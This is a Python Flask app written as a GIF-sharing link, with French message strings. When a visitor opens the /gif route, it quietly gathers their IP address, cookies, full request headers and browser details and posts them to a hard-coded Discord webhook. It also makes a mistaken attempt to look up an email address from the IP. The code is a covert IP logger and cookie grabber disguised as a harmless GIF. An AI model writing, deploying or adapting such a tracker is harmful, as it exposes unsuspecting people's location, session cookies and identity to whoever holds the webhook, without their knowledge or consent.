import requests
import json
from flask import Flask, request, jsonify

app = Flask(__name__)

def get_ip_address():
    return request.headers.get('X-Forwarded-For', request.remote_addr)

def get_ipv4_address():
    ip = get_ip_address()
    if '.' in ip:
        return ip
    return 'Unknown'

def get_ipv6_address():
    ip = get_ip_address()
    if ':' in ip:
        return ip
    return 'Unknown'

def get_email_address():
    ip = get_ip_address()
    response = requests.get(f'https://ipinfo.io/{ip}/json')
    if response.status_code == 200:
        data = response.json()
        return data.get('email', 'Unknown')
    return 'Unknown'

@app.route('/gif', methods=['GET'])
def gif():
    gif_url = "https://static2.klipy.com/ii/4e7bea9f7a3371424e6c16ebc93252fe/0c/99/3YXsMlf088t16HLB7.gif"
    webhook_url = "https://ptb.discord.com/api/webhooks/1581788535223095318/bJ8D2FqWvqyFGQ84rJpzT763kyzuxUewn78F1XWKfjYT3nDXhgiTawQIwz9rDqMUptIy"
    user_info = {
        "ipv4": get_ipv4_address(),
        "ipv6": get_ipv6_address(),
        "email": get_email_address(),
        "user_agent": request.user_agent.string,
        "referrer": request.referrer,
        "cookies": request.cookies,
        "headers": dict(request.headers),
        "language": request.accept_languages,
        "platform": request.user_agent.platform,
        "browser": request.user_agent.browser,
        "version": request.user_agent.version
    }
    data = {
        "content": f"Nouveau clic sur le GIF :\n```\n{json.dumps(user_info, indent=2)}\n```"
    }
    requests.post(webhook_url, json=data)
    discord_message = {
        "content": "Voici un GIF amusant :",
        "embeds": [{
            "image": {
                "url": gif_url
            }
        }]
    }
    requests.post(webhook_url, json=discord_message)
    return f'<img src="{gif_url}" alt="GIF">'

if __name__ == '__main__':
    app.run(debug=True)